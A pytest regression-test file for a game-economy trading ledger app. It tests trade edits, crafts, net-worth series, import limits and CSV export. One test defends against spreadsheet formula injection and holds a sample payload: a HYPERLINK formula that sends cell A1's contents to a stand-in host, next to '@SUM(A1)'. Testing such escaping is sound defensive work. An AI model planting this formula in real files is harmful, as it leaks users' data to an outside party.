"""P15 review, area G1 (the ledger, the inventory, the sell advisor): one test per finding,
named after it. The reproductions of sessions 1 and 3, kept as regression tests."""

from __future__ import annotations

from typing import Any

import psycopg
import pytest
from fastapi.testclient import TestClient

from tests.test_users import two  # noqa: F401 - the fixture: admin, bob, a P08 house

Two = tuple[TestClient, TestClient, psycopg.Connection]


@pytest.fixture
def pair(two: Two) -> Two:  # noqa: F811 - the imported fixture
    return two


def _trade(side: str, qty: Any, unit: Any = None, **kw: Any) -> dict[str, Any]:
    return {
        "side": side,
        "qty": qty,
        "unit_price": unit,
        "house_id": 111,
        "sku_id": 1,
        "ts": kw.pop("ts", "2026-12-10T12:00:00Z"),
        **kw,
    }


def _soft(a: TestClient) -> TestClient:
    """The same session, but a server error comes back as its 500 answer."""
    return TestClient(
        a.app,
        base_url=str(a.base_url),
        headers=dict(a.headers),
        cookies=a.cookies,
        raise_server_exceptions=False,
    )


def _dip(db: psycopg.Connection) -> tuple[int, int, int]:
    """The seed's dip deal on sku 1: (opp_id, qty, buy_cost)."""
    row = db.execute(
        "SELECT opp_id, qty, buy_cost FROM opportunity WHERE active AND sku_id = 1"
        " AND strategy = 'dip' AND profile = 'balanced'"
    ).fetchone()
    assert row is not None
    return int(row[0]), int(row[1]), int(row[2])


# -- g1-2 = i-2, g1-9: an edit keeps the trade's link to its opportunity -------------------


@pytest.mark.db
def test_g1_2_an_edit_keeps_the_opportunity_of_the_trade(pair: Two) -> None:
    """The edit form sends no `opp_id` (`editInit`). The buy logged with "I bought this"
    keeps its link, so the deal is still scored after its note was edited."""
    a, _, db = pair
    opp_id, qty, cost = _dip(db)
    body = _trade("buy", qty, None, total=cost, opp_id=opp_id)
    tid = a.post("/api/trades", json=body).json()["trade_ids"][0]
    r = a.put(f"/api/trades/{tid}", json=_trade("buy", qty, None, total=cost, note="x"))
    assert r.status_code == 200, r.text
    assert db.execute("SELECT opp_id FROM trade WHERE trade_id = %s", (tid,)).fetchone() == (
        opp_id,
    )
    a.post("/api/trades", json=_trade("sell", qty, 10**6, ts="2026-12-12T12:00:00Z"))
    (row,) = a.get("/api/advice-scores").json()["items"]
    assert (row["bought"], row["sold"], row["done"]) == (qty, qty, True), row


@pytest.mark.db
def test_g1_9_an_edit_cannot_set_or_change_the_opportunity(pair: Two) -> None:
    """The body's `opp_id` is ignored by an edit: an id that does not exist is not stored
    on a plain trade, and a linked trade cannot be moved to another id."""
    a, _, db = pair
    opp_id, _, _ = _dip(db)
    plain = a.post("/api/trades", json=_trade("buy", 5, 600)).json()["trade_ids"][0]
    linked = a.post("/api/trades", json=_trade("buy", 5, 600, opp_id=opp_id)).json()["trade_ids"][0]
    for tid in (plain, linked):
        r = a.put(f"/api/trades/{tid}", json=_trade("buy", 5, 600, opp_id=10**9))
        assert r.status_code == 200, r.text
    got: dict[int, int | None] = dict(db.execute("SELECT trade_id, opp_id FROM trade").fetchall())
    assert got == {plain: None, linked: opp_id}


# -- g1-4 = i-3: an edit that names no time keeps the trade's time -------------------------


@pytest.mark.db
def test_g1_4_an_edit_without_a_time_keeps_the_trades_time(pair: Two) -> None:
    """The edit form shows the time to the minute. It now sends a time only when the user
    changed it, and a `PUT` without `ts` keeps the stored time, seconds included: the
    order of the lots and the profit of an earlier sale stay as they were."""
    a, _, db = pair
    a.post("/api/trades", json=_trade("buy", 10, 100, ts="2026-12-10T12:00:10Z"))
    b2 = a.post("/api/trades", json=_trade("buy", 10, 200, ts="2026-12-10T12:00:20Z")).json()
    s = a.post("/api/trades", json=_trade("sell", 10, 300, ts="2026-12-10T12:00:40Z")).json()
    before = a.get("/api/pnl?from=2026-12-01&to=2026-12-31").json()["total"]
    assert before == 2850 - 1000
    for ts in (None, ""):
        edit = _trade("buy", 10, None, total=2000, ts=ts, note="typo fixed")
        assert a.put(f"/api/trades/{b2['trade_ids'][0]}", json=edit).status_code == 200
    edit = _trade("sell", 10, None, total=3000, note="x")
    del edit["ts"]
    r = a.put(f"/api/trades/{s['trade_ids'][0]}", json=edit)
    assert r.status_code == 200, r.text  # was: 400 "... but only 0 are held then"
    assert a.get("/api/pnl?from=2026-12-01&to=2026-12-31").json()["total"] == before
    times = [f"{t:%H:%M:%S}" for (t,) in db.execute("SELECT ts FROM trade ORDER BY trade_id")]
    assert times == ["12:00:10", "12:00:20", "12:00:40"]
    # a time in the body still moves the trade
    edit = _trade("sell", 10, None, total=3000, ts="2026-12-11T09:30:00Z")
    assert a.put(f"/api/trades/{s['trade_ids'][0]}", json=edit).status_code == 200
    got = db.execute("SELECT ts FROM trade ORDER BY ts DESC LIMIT 1").fetchone()
    assert got is not None and f"{got[0]:%d %H:%M:%S}" == "11 09:30:00"


# -- g1-3 = i-4: the type "Move" can be saved ----------------------------------------------


def test_g1_3_a_move_needs_no_price() -> None:
    from fah.ledger import core

    assert core.complete_money("move", 5, None, None, None, 500) == (0, 0, 0)
    assert core.complete_money("craft_in", 5, None, None, None, 500) == (0, 0, 0)
    for side in ("buy", "sell", "vendor_sell", "craft_out", "deposit_lost", "adjust"):
        with pytest.raises(core.LedgerError, match="unit price or a total"):
            core.complete_money(side, 5, None, None, None, 500)


@pytest.mark.db
def test_g1_3_a_move_as_the_form_sends_it(pair: Two) -> None:
    """The form shows no price field for a move and sends neither `unit_price` nor
    `total` (`tradeBody`). The move is stored, and the move that "I bought this" writes
    for a route can be edited."""
    a, _, _ = pair
    assert a.post("/api/trades", json=_trade("buy", 5, 600, house_id=117)).status_code == 201
    body = {"side": "move", "house_id": 117, "sku_id": 1, "qty": 5, "to_house": 111}
    r = a.post("/api/trades", json=body)
    assert r.status_code == 201, r.text  # was: 400 "give a unit price or a total"
    ids = a.post("/api/trades", json=_trade("buy", 5, 600, house_id=117, move_to=111)).json()[
        "trade_ids"
    ]
    r = a.put(f"/api/trades/{ids[1]}", json={**body, "qty": 4})
    assert r.status_code == 200, r.text
    held = {(p["house_id"], p["qty"]) for p in a.get("/api/positions").json()["items"]}
    assert held == {(111, 9), (117, 1)}


# -- g1-5, g1-9 (craft): a craft logged from a craft plan is scored -----------------------


def _recipe(db: psycopg.Connection, recipe_id: int = 900, product: int = 4) -> None:
    db.execute(
        "INSERT INTO profession (profession_id, name) VALUES (165, 'Leatherworking')"
        " ON CONFLICT DO NOTHING"
    )
    db.execute(
        "INSERT INTO recipe (recipe_id, profession_id, name, crafted_item_id, yield_min,"
        " yield_max, status, source) VALUES (%s, 165, 'Thing', %s, 1, 1, 'ok', 'blizzard')",
        (recipe_id, product),
    )
    db.execute("INSERT INTO recipe_reagent VALUES (%s, 3, 1)", (recipe_id,))
    db.execute("INSERT INTO vendor_item (item_id, price) VALUES (3, 50) ON CONFLICT DO NOTHING")


def _craft_opp(db: psycopg.Connection, recipe_id: int = 900, sku: int = 4) -> int:
    row = db.execute(
        "INSERT INTO opportunity (generated_at, snapshot_ts, strategy, buy_house, sell_house,"
        " sku_id, recipe_id, qty, max_buy_price, buy_cost, sell_price, exp_profit, cons_profit,"
        " roi, days_to_sell, confidence, score, user_id) VALUES (now(), now(), 'craft', 111,"
        " 111, %s, %s, 2, 50, 100, 500, 800, 600, 8, 1, 0.9, 1, 0) RETURNING opp_id",
        (sku, recipe_id),
    ).fetchone()
    assert row is not None
    return int(row[0])


@pytest.mark.db
def test_g1_5_a_craft_logged_from_a_craft_plan_is_scored(pair: Two) -> None:
    """The Recipe page sends the craft plan's id with "crafted k". The prediction is kept
    (`trade_advice`) on the product row, and the craft shows in /api/advice-scores as a
    buy logged with "I bought this" does."""
    a, _, db = pair
    _recipe(db)
    opp = _craft_opp(db)
    r = a.post("/api/trades/craft", json={"recipe_id": 900, "crafts": 2, "opp_id": opp})
    assert r.status_code == 201, r.text
    assert a.post("/api/trades", json=_trade("sell", 2, 500, sku_id=4, ts=None)).status_code == 201
    kept = db.execute(
        "SELECT t.side, ad.opp_id, ad.strategy, ad.qty, ad.exp_profit FROM trade_advice ad"
        " JOIN trade t USING (trade_id)"
    ).fetchall()
    assert kept == [("craft_out", opp, "craft", 2, 800)]
    (row,) = a.get("/api/advice-scores").json()["items"]
    assert (row["opp_id"], row["strategy"], row["bought"], row["sold"]) == (opp, "craft", 2, 2)
    # 2 sold at 500 on a 5% house: 1,000 - 50 cut - 100 of vendor reagents
    assert (row["pred_profit"], row["realized"], row["done"]) == (800, 850, True)


@pytest.mark.db
def test_g1_5_a_craft_takes_only_a_craft_plan_of_its_recipe(pair: Two) -> None:
    """An id that does not exist, a flip's id and the plan of another recipe are a 400,
    as `POST /api/trades` answers for an unknown opportunity; nothing is stored."""
    a, _, db = pair
    _recipe(db)
    _recipe(db, recipe_id=901, product=2)
    other = _craft_opp(db, recipe_id=901, sku=2)
    dip, _, _ = _dip(db)
    for opp in (10**9, dip, other):
        r = a.post("/api/trades/craft", json={"recipe_id": 900, "crafts": 1, "opp_id": opp})
        assert r.status_code == 400 and "opportunity" in r.json()["error"], (opp, r.text)
    assert db.execute("SELECT count(*) FROM trade").fetchone() == (0,)


# -- g1-6: the net worth series walks the ledger once -------------------------------------


def _busy_ledger(days: int, per_day: int) -> list[Any]:
    """`per_day` trades a day over 40 items: buys, sales, moves and crafts."""
    import random
    from datetime import UTC, datetime, timedelta

    from fah.ledger import core

    rnd = random.Random(7)
    t0 = datetime(2026, 3, 1, 5, tzinfo=UTC)  # the range crosses the clock change
    held: dict[tuple[int, int], int] = {}
    out: list[core.Trade] = []
    batch = 0
    for i in range(days * per_day):
        ts = t0 + timedelta(days=i // per_day, minutes=(i % per_day) * 31)
        sku, tid = rnd.randrange(40), len(out) + 1
        have = held.get((111, sku), 0)
        roll = rnd.random()
        if have >= 20 and roll < 0.35:
            out.append(core.Trade(tid, ts, 111, sku, "sell", 20, 150, 3000, 150))
            held[(111, sku)] = have - 20
        elif have >= 20 and roll < 0.45:
            out.append(core.Trade(tid, ts, 111, sku, "move", 10, 0, 0, to_house=117))
            held[(111, sku)] = have - 10
        elif have >= 20 and roll < 0.55:
            batch += 1
            out.append(core.Trade(tid, ts, 111, sku, "craft_in", 10, 0, 0, batch=batch))
            out.append(core.Trade(tid + 1, ts, 111, 100 + sku, "craft_out", 1, 0, 0, batch=batch))
            held[(111, sku)] = have - 10
        else:
            out.append(core.Trade(tid, ts, 111, sku, "buy", 20, 100 + i % 7, 20 * (100 + i % 7)))
            held[(111, sku)] = have + 20
    return out


def test_g1_6_net_worth_series_applies_every_trade_once(monkeypatch: pytest.MonkeyPatch) -> None:
    """The chart's cost was days x trades (the whole ledger replayed for each day). Each
    trade is applied once now, and every point is what a replay up to the end of its day
    gives (the definition)."""
    from datetime import timedelta
    from functools import partial

    from fah.ledger import core

    trades = _busy_ledger(60, 12)
    first = core.realm_day(trades[0].ts) - timedelta(days=2)  # two empty days before
    last = core.realm_day(trades[-1].ts) + timedelta(days=2)
    anchors = [core.Anchor(trades[len(trades) // 2].ts, 5_000_000)]
    cuts = {111: 500, 117: 1500}

    def price(d: Any, house: int, sku: int) -> int | None:
        return None if (sku + d.day) % 5 == 0 else 90 + sku + d.day

    want = []
    flows = [(t.ts, c) for t in core.order(trades) if (c := core.cash_flow(t))]
    d = first
    while d <= last:
        led = core.replay(trades, until=core.day_end(d))
        pv, at_cost = core.positions_value(led.open_positions(), partial(price, d), cuts)
        cost = sum(p.cost_basis for p in led.open_positions())
        wallet = core.wallet_at(core.day_end(d), anchors, flows)
        want.append(core.WorthPoint(d, wallet, pv, at_cost, cost))
        d += timedelta(days=1)

    calls = 0
    real_apply = core.apply

    def counting(*args: Any) -> None:
        nonlocal calls
        calls += 1
        real_apply(*args)

    monkeypatch.setattr(core, "apply", counting)
    got = core.net_worth_series(trades, anchors, price, cuts, first, last)
    assert got == want
    assert calls == len(trades)  # was: one replay of the whole ledger per day
    # a range that starts inside the ledger still counts the trades before it
    monkeypatch.setattr(core, "apply", real_apply)
    mid = first + timedelta(days=30)
    assert core.net_worth_series(trades, anchors, price, cuts, mid, last) == want[30:]


# -- g1-7: one set of limits for the form and the import -----------------------------------

HEAD = "ts,house_id,sku_id,side,qty,unit_price,total,cut,opp_id,note,source\n"


def _imp(c: TestClient, text: str, dry: bool = False) -> Any:
    return c.post(f"/api/trades/import?dry_run={'true' if dry else 'false'}", content=text.encode())


@pytest.mark.db
def test_g1_7_a_total_computed_from_the_unit_price_is_bounded(pair: Two) -> None:
    """The total was checked against 10^15 copper only when it was typed. Computed from
    unit price x quantity it has the same limit: 9,000 x 10^15 was stored, 10,000 x 10^15
    was an HTTP 500, and three such rows broke /api/positions and /api/plan."""
    a, _, db = pair
    c = _soft(a)
    for qty in (9000, 10**4):
        r = c.post("/api/trades", json=_trade("buy", qty, 10**15))
        assert r.status_code == 400 and "10^15" in r.json()["error"], (qty, r.text)
    assert db.execute("SELECT count(*) FROM trade").fetchone() == (0,)
    # the limit itself is allowed, on both paths
    assert c.post("/api/trades", json=_trade("buy", 10**7, 10**8)).status_code == 201
    assert c.post("/api/trades", json=_trade("buy", 1, None, total=10**15)).status_code == 201
    for u in ("/api/positions", "/api/plan", "/api/trades"):
        assert c.get(u).status_code == 200, u


@pytest.mark.db
def test_g1_7_the_import_has_the_limits_of_the_form(pair: Two) -> None:
    """Quantity up to 10^7, money up to 10^15 copper, as in the form. "Check" (the dry
    run) names the same line as the import."""
    a, _, db = pair
    rows = [
        "2026-12-10T12:00:00Z,111,1,buy,2000000000,4000000000,,,,,",  # was stored
        "2026-12-10T12:00:00Z,111,1,buy,10000001,1,,,,,",
        "2026-12-10T12:00:00Z,111,1,buy,10,,1000000000000001,,,,",
        "2026-12-10T12:00:00Z,111,1,sell,1,1,1,1000000000000001,,,",
    ]
    for row in rows:
        for dry in (True, False):
            r = _imp(_soft(a), HEAD + row + "\n", dry)
            assert r.status_code == 400 and r.json()["errors"][0]["line"] == 2, (row, r.text)
    assert db.execute("SELECT count(*) FROM trade").fetchone() == (0,)
    ok = "2026-12-10T12:00:00Z,111,1,buy,10000000,100000000,,,,,\n"
    assert _imp(a, HEAD + ok).status_code == 200


# -- g1-8: bad input is a 400 or an error of its line, never an HTTP 500 -------------------


@pytest.mark.db
@pytest.mark.parametrize(
    "body",
    [
        _trade("buy", 1, 1, ts="0001-01-01T00:00:00+01:00"),
        _trade("buy", 1, 1, ts="9999-12-31T23:59:59-01:00"),
        _trade("buy", 1, 1, note="a\x00b"),
    ],
    ids=["ts-before-year-1", "ts-after-year-9999", "note-with-NUL"],
)
def test_g1_8_bad_form_input_is_a_400(pair: Two, body: dict[str, Any]) -> None:
    a, _, db = pair
    r = _soft(a).post("/api/trades", json=body)
    assert r.status_code == 400, r.text  # was: 500
    assert db.execute("SELECT count(*) FROM trade").fetchone() == (0,)


@pytest.mark.db
@pytest.mark.parametrize(
    "url",
    [
        "/api/networth?to=9999-12-31",
        "/api/networth?to=0001-01-01",
        "/api/networth?from=0001-01-01",
        "/api/pnl?to=0001-01-01",
        "/api/pnl?to=9999-12-31",
        "/api/pnl?from=0001-01-01&to=9999-12-31",
        "/api/trades?from=0001-01-01&to=9999-12-31",
    ],
)
def test_g1_8_a_date_range_at_the_edge_of_the_calendar_is_no_500(pair: Two, url: str) -> None:
    a, _, _ = pair
    a.post("/api/trades", json=_trade("buy", 1, 1))
    r = _soft(a).get(url)
    assert r.status_code in (200, 400), r.text  # was: 500 OverflowError
    if "networth" in url and r.status_code == 200:
        assert len(r.json()["points"]) <= 400


@pytest.mark.db
@pytest.mark.parametrize(
    "row",
    [
        "2026-12-10T12:00:00Z,111,1,buy,1000000000000,1,,,,,",
        "2026-12-10T12:00:00Z,111,1,buy,1,,1000000000000000000000,,,,",
        "2026-12-10T12:00:00Z,111,1,buy,1,1,,,1000000000000000000000,,",
        "2026-12-10T12:00:00Z,111,1,buy,1,1,,,-1,,",
        "0001-01-01T00:00:00+01:00,111,1,buy,1,1,,,,,",
        "9999-12-31T23:59:59-01:00,111,1,buy,1,1,,,,,",
        "2026-12-10T12:00:00Z,111,1,buy,1,1,,,,a\x00b,",
        "2026-12-10T12:00:00Z,111,1,buy,1,1,,,,,a\x00b",
        '2026-12-10T12:00:00Z,111,1,buy,1,1,,,,"' + "x" * 140_000 + '",',
    ],
    ids=[
        "qty-10^12",
        "total-10^21",
        "opp-10^21",
        "opp-negative",
        "ts-before-year-1",
        "ts-after-year-9999",
        "note-NUL",
        "source-NUL",
        "cell-140k",
    ],
)
def test_g1_8_a_bad_import_row_is_an_error_of_its_line(pair: Two, row: str) -> None:
    """ "Check" (the dry run) and the import give the same answer: a 400 that names line
    2. Before, "Check" said "1 rows are fine" for four of these and the import then
    answered "internal error"."""
    a, _, db = pair
    c = _soft(a)
    good = "2026-12-10T11:00:00Z,111,1,buy,1,1,,,,,\n"
    for dry in (True, False):
        r = _imp(c, HEAD + row + "\n" + good, dry)
        assert r.status_code == 400, (dry, r.status_code, r.text[:200])
        assert [e["line"] for e in r.json()["errors"]] == [2], r.json()["errors"]
    assert db.execute("SELECT count(*) FROM trade").fetchone() == (0,)


# -- g1-11: a unit price and a total that disagree are refused ----------------------------


def test_g1_11_money_agrees() -> None:
    from fah.ledger import core

    assert core.money_agrees(10, 100, 1000)  # the total is unit price x quantity
    assert core.money_agrees(3, 33, 100)  # the unit price is the total per unit, rounded
    assert core.money_agrees(2, 3, 5)  # 2.5 rounds half up to 3
    assert core.money_agrees(-5, 0, 0)  # an adjustment that removes units
    assert not core.money_agrees(10, 100, 5)
    assert not core.money_agrees(10, 60, 1000)
    assert not core.money_agrees(2, 2, 5)


@pytest.mark.db
def test_g1_11_a_unit_price_and_a_total_that_disagree(pair: Two) -> None:
    """The ledger computes with the total, the table shows the unit price. 10 units at
    100 each with a total of 5 was stored as given; a file whose unit price was changed
    in a spreadsheet (100 -> 60, total still 1,000) was imported as "60 each"."""
    a, b, db = pair
    r = a.post("/api/trades", json=_trade("buy", 10, 100, total=5))
    assert r.status_code == 400 and "give one of the two" in r.json()["error"], r.text
    # the two shapes the form and the export write are accepted
    assert a.post("/api/trades", json=_trade("buy", 10, 100, total=1000)).status_code == 201
    assert a.post("/api/trades", json=_trade("buy", 3, 33, total=100)).status_code == 201
    text = a.get("/api/trades/export").text
    assert ",buy,10,100,1000," in text and ",buy,3,33,100," in text
    for dry in (True, False):
        r = _imp(b, text.replace(",buy,10,100,1000,", ",buy,10,60,1000,"), dry)
        assert r.status_code == 400, r.text
        (err,) = r.json()["errors"]
        assert "give one of the two" in err["message"] and err["line"] in (2, 3)
    assert db.execute("SELECT count(*) FROM trade WHERE user_id = 2").fetchone() == (0,)
    assert _imp(b, text).status_code == 200  # the export itself imports again


# -- g1-12: the import refuses a time in the future, as the form does ----------------------


@pytest.mark.db
def test_g1_12_the_import_refuses_a_time_in_the_future(pair: Two) -> None:
    """A typo in the year (2062 for 2026) on a buy of 5 was imported: Inventory showed 5
    units held, and their sale today was refused with "only 0 are held then"."""
    a, _, db = pair
    for ts in ("2062-12-10T12:00:00Z", "9999-12-31T22:00:00Z"):
        for dry in (True, False):
            r = _imp(_soft(a), HEAD + f"{ts},111,1,buy,5,100,,,,,\n", dry)
            assert r.status_code == 400, (ts, dry, r.text)
            assert r.json()["errors"] == [{"line": 2, "message": "ts must not be in the future"}]
    assert db.execute("SELECT count(*) FROM trade").fetchone() == (0,)


# -- g1-13: a trade deleted by another request meanwhile is a 404 --------------------------


@pytest.mark.db
@pytest.mark.parametrize("verb", ["delete", "put"])
def test_g1_13_a_trade_gone_since_it_was_read_is_a_404(
    pair: Two, monkeypatch: pytest.MonkeyPatch, verb: str
) -> None:
    """A double click on Delete, or an edit in one tab and a delete in another: the second
    request has read the trade before the first commits, waits for the ledger lock and
    then finds the id gone. The interleaving is forced: the trade is deleted right after
    the handler has read it."""
    from fah.ledger import store

    a, _, db = pair
    body = _trade("buy", 1, 1)
    tid = a.post("/api/trades", json=body).json()["trade_ids"][0]
    real = store.load_trades
    calls = 0

    def racing(conn: psycopg.Connection, uid: int) -> list[Any]:
        nonlocal calls
        got = real(conn, uid)
        calls += 1
        if calls == 1:  # the other request's delete commits now
            db.execute("DELETE FROM trade WHERE trade_id = %s", (tid,))
        return got

    monkeypatch.setattr(store, "load_trades", racing)
    c = _soft(a)
    url = f"/api/trades/{tid}"
    r = c.delete(url) if verb == "delete" else c.put(url, json=body)
    assert (r.status_code, r.json()) == (404, {"error": "no such trade"})  # was: 500 KeyError


# -- g1-10: an exported text cell does not start a spreadsheet formula ---------------------


def test_g1_10_text_cells_are_escaped_and_read_back() -> None:
    from fah.ledger import csvio

    for raw in ("=1+1", "+1+1", "-2", "@SUM(A1)", "\tx", "'=1+1", "''@x"):
        assert csvio.safe_text(raw) == "'" + raw
        assert csvio.plain_text(csvio.safe_text(raw)) == raw
    for raw in ("", "bought low", "a=b", "'quoted'", "5 - 3", "'"):
        assert csvio.safe_text(raw) == raw and csvio.plain_text(raw) == raw


@pytest.mark.db
def test_g1_10_exported_text_cells_do_not_start_a_formula(pair: Two) -> None:
    """bob writes a note; the admin exports bob's ledger (`?user=2`) and opens it in a
    spreadsheet, which runs a cell that starts with = + - @ as a formula. The text cells
    (note, source, item name) get a leading apostrophe; the number cells stay numbers,
    and the file imports back to the same rows."""
    import csv
    import io

    a, b, db = pair
    note = '=HYPERLINK("https://example.invalid/?x="&A1,"see")'
    assert b.post("/api/trades", json=_trade("buy", 5, 1, note=note)).status_code == 201
    drop = _trade("adjust", -2, 0, ts="2026-12-10T14:00:00Z")
    assert b.post("/api/trades", json=drop).status_code == 201
    text = HEAD + "2026-12-10T13:00:00Z,111,1,buy,1,1,,,,+1+1,@SUM(A1)\n"
    assert _imp(b, text).status_code == 200
    db.execute(
        "UPDATE item SET name = '-Item' WHERE item_id = (SELECT item_id FROM sku WHERE sku_id = 1)"
    )
    out = a.get("/api/trades/export?user=2").text
    rows = list(csv.DictReader(io.StringIO(out)))
    cells = [r[k] for r in rows for k in ("item_name", "note", "source")]
    assert [c for c in cells if c[:1] in ("=", "+", "-", "@", "\t", "\r")] == []
    assert [r["note"] for r in rows] == ["'" + note, "'+1+1", ""]
    assert rows[1]["source"] == "'@SUM(A1)" and rows[0]["item_name"] == "'-Item"
    assert rows[2]["qty"] == "-2"  # a number column is not text
    # the admin imports bob's file into the own (empty) ledger: the same rows, the same text
    assert _imp(a, out).status_code == 200
    assert a.get("/api/trades/export").text == out
    got = db.execute("SELECT note, source FROM trade WHERE user_id = 1 ORDER BY ts").fetchall()
    assert got == [(note, "form"), ("+1+1", "@SUM(A1)"), ("", "form")]


# -- g1-16: the positions carry the time of the prices they are built on -------------------


@pytest.mark.db
def test_g1_16_positions_carry_the_time_of_the_prices(pair: Two) -> None:
    """Spec 09 section 1: "Every response that depends on market data carries
    `snapshot_ts`." /api/positions gives the lowest price, the liquidation value and the
    sell advice from the current book; it now names the time of that book per house, with
    the block `/api/opportunities` has (time, age, stale)."""
    a, _, _ = pair
    assert a.get("/api/positions").json()["snapshots"] == []  # nothing held: no house
    assert a.post("/api/trades", json=_trade("buy", 5, 600)).status_code == 201
    assert a.post("/api/trades", json=_trade("buy", 5, 600, house_id=117)).status_code == 201
    pos = a.get("/api/positions").json()
    assert pos["items"][0]["advice"]["option"] is not None  # advice from the current book
    snaps = pos["snapshots"]
    assert [s["house_id"] for s in snaps] == [111, 117]
    assert all(set(s) == {"house_id", "ts", "age_minutes", "stale"} for s in snaps)
    theirs = {s["house_id"]: s for s in a.get("/api/opportunities").json()["snapshots"]}
    for s in snaps:
        assert (s["ts"], s["stale"]) == (
            theirs[s["house_id"]]["ts"],
            theirs[s["house_id"]]["stale"],
        )
    assert snaps[0]["ts"] is not None


# -- l-2: the totals say which part of them is only the cost -------------------------------


@pytest.mark.db
def test_l_2_totals_say_which_part_is_only_the_cost(pair: Two) -> None:
    """Rule "insufficient data means no number". A position that is not listed, or has no
    fair value, counts at its cost in the totals of the Inventory page ("If sold now",
    "At fair value", "Net worth"). The totals now name that part, so the page can say so
    instead of showing the cost as if it were a price."""
    a, _, db = pair
    a.post("/api/trades", json=_trade("buy", 10, 100))  # sku 1: a fair value in the seed
    a.post("/api/trades", json=_trade("buy", 4, 50, sku_id=2))
    db.execute("DELETE FROM sku_latest WHERE house_id = 111 AND sku_id = 2")
    db.execute("DELETE FROM sku_stats WHERE house_id = 111 AND sku_id = 2")
    db.execute("UPDATE sku_latest SET min_price = 901 WHERE house_id = 111 AND sku_id = 1")
    pos = a.get("/api/positions").json()
    by_sku = {p["sku_id"]: p for p in pos["items"]}
    assert by_sku[2]["liquidation"] is None and by_sku[2]["fair"] is None
    assert by_sku[1]["liquidation"] == 8550 and by_sku[1]["fair"] is not None
    t = pos["totals"]
    assert (t["cost_basis"], t["liquidation_at_cost"], t["fair_at_cost"]) == (1200, 200, 200)
    assert t["liquidation"] == 8550 + 200 and t["fair"] == by_sku[1]["fair"] + 200
    # nothing has a price: both totals are the cost, and the answer says so
    db.execute("DELETE FROM sku_latest WHERE house_id = 111")
    db.execute("DELETE FROM sku_stats WHERE house_id = 111")
    t = a.get("/api/positions").json()["totals"]
    assert t == {
        "cost_basis": 1200,
        "liquidation": 1200,
        "fair": 1200,
        "liquidation_at_cost": 1200,
        "fair_at_cost": 1200,
    }


# -- X-3: the daily prices of the net worth series are read by house and sku ---------------


@pytest.mark.db
def test_x_3_close_min_lookup_reads_the_houses_of_the_ledger(db: psycopg.Connection) -> None:
    """`close_min_lookup` had no `house_id` predicate and scanned all of `sku_day` (144 ms
    at 3.5 M rows against 0.8 ms). It now asks for the ledger's houses, which the primary
    key (house_id, sku_id, day) serves. The result is pinned here: per (day, house, sku)
    the day's price, else the latest earlier one of up to 7 days before."""
    from datetime import date

    from fah.db.migrate import migrate
    from fah.ledger import store

    migrate(db)
    db.execute(
        "INSERT INTO sku_day (house_id, sku_id, day, close_min, n_snapshots) VALUES"
        " (111, 1, '2026-12-01', 100, 1), (111, 1, '2026-12-05', 105, 1),"
        " (111, 1, '2026-12-06', NULL, 1), (111, 2, '2026-12-05', 300, 1),"
        " (114, 1, '2026-12-05', 400, 1), (117, 1, '2026-12-05', 900, 1),"
        " (111, 1, '2026-11-20', 50, 1), (111, 3, '2026-12-05', 777, 1)"
    )
    first, last = date(2026, 12, 4), date(2026, 12, 20)
    look = store.close_min_lookup(db, [111, 114], [1, 2], first, last)
    assert look(date(2026, 12, 4), 111, 1) == 100  # carried from 1 December (3 days)
    assert look(date(2026, 12, 5), 111, 1) == 105
    assert look(date(2026, 12, 6), 111, 1) == 105  # a day without a price takes the last
    assert look(date(2026, 12, 12), 111, 1) == 105  # 7 days later: still carried
    assert look(date(2026, 12, 13), 111, 1) is None  # 8 days: too old
    assert look(date(2026, 12, 5), 111, 2) == 300
    assert look(date(2026, 12, 5), 114, 1) == 400  # each house has its own price
    assert look(date(2026, 12, 4), 114, 1) is None
    assert look(date(2026, 12, 5), 117, 1) is None  # a house the ledger does not use
    assert look(date(2026, 12, 5), 111, 3) is None  # a sku the ledger does not hold
    assert store.close_min_lookup(db, [], [], first, last)(first, 111, 1) is None


# -- Q8: "Check" says how many rows of the file are already in the ledger ------------------


@pytest.mark.db
def test_q8_check_names_the_rows_that_are_already_in_the_ledger(pair: Two) -> None:
    """Importing the same file twice doubles the ledger, and "Check" said "2 rows are
    fine" both times. Import still appends (spec 09: "import appends"), but the answer
    now counts the rows of the file that the ledger already holds: same time, house,
    item, type, quantity and total."""
    a, b, _ = pair
    a.post("/api/trades", json=_trade("buy", 10, 100, ts="2026-12-10T10:00:00.250Z"))
    a.post("/api/trades", json=_trade("sell", 10, 150, ts="2026-12-10T11:00:00Z"))
    text = a.get("/api/trades/export").text
    fresh = _imp(b, text, dry=True).json()  # bob's ledger is empty
    assert (fresh["valid"], fresh["duplicates"]) == (2, 0)
    dry = _imp(a, text, dry=True).json()
    assert (dry["valid"], dry["duplicates"], dry["errors"]) == (2, 2, [])
    # one row changed (another quantity), one row new: only the unchanged row counts
    more = text.replace(",sell,10,150,1500,", ",sell,4,150,600,")
    more += "2026-12-11T09:00:00Z,111,1,,,buy,3,100,300,,,,,,,\n"
    assert _imp(a, more, dry=True).json()["duplicates"] == 1
    # a row that is in the file twice and once in the ledger is counted once
    twice = text + text.splitlines()[1] + "\n"
    assert _imp(a, twice, dry=True).json()["duplicates"] == 2
    # the import itself still appends, and says what it added on top
    done = _imp(a, text).json()
    assert (done["imported"], done["duplicates"]) == (2, 2)
    assert a.get("/api/trades").json()["total"] == 4
    assert _imp(a, text, dry=True).json()["duplicates"] == 2


# -- "To check" of G1: a back-dated craft counts the reagents held at its time -------------


@pytest.mark.db
def test_g1_check_a_backdated_craft_counts_the_reagents_held_then(pair: Two) -> None:
    """ "Crafted k" decided from the stock held now how many vendor reagents to buy. A
    reagent bought after the craft's time cannot have gone into it: the craft was refused
    with "only 0 are held then", although the reagent is sold by a vendor. Now the smaller
    of the stock at the craft's time and the stock now counts as held."""
    a, _, db = pair
    _recipe(db)  # recipe 900: 1 x item 3 (vendor price 50) makes item 4
    buy = _trade("buy", 5, 50, sku_id=3, ts="2026-12-18T10:00:00Z")
    assert a.post("/api/trades", json=buy).status_code == 201
    craft = {"recipe_id": 900, "crafts": 2, "ts": "2026-12-17T10:00:00Z"}
    r = a.post("/api/trades/craft", json=craft)
    assert r.status_code == 201, r.text  # was: 400 "craft_in of 2 units ... only 0 are held then"
    rows = [
        (t["ts"][:10], t["side"], t["sku_id"], t["qty"], t["total"])
        for t in reversed(a.get("/api/trades").json()["items"])
    ]
    assert rows == [
        ("2026-12-17", "buy", 3, 2, 100),  # the vendor reagent, bought at the craft's time
        ("2026-12-17", "craft_in", 3, 2, 0),
        ("2026-12-17", "craft_out", 4, 2, 0),
        ("2026-12-18", "buy", 3, 5, 250),
    ]
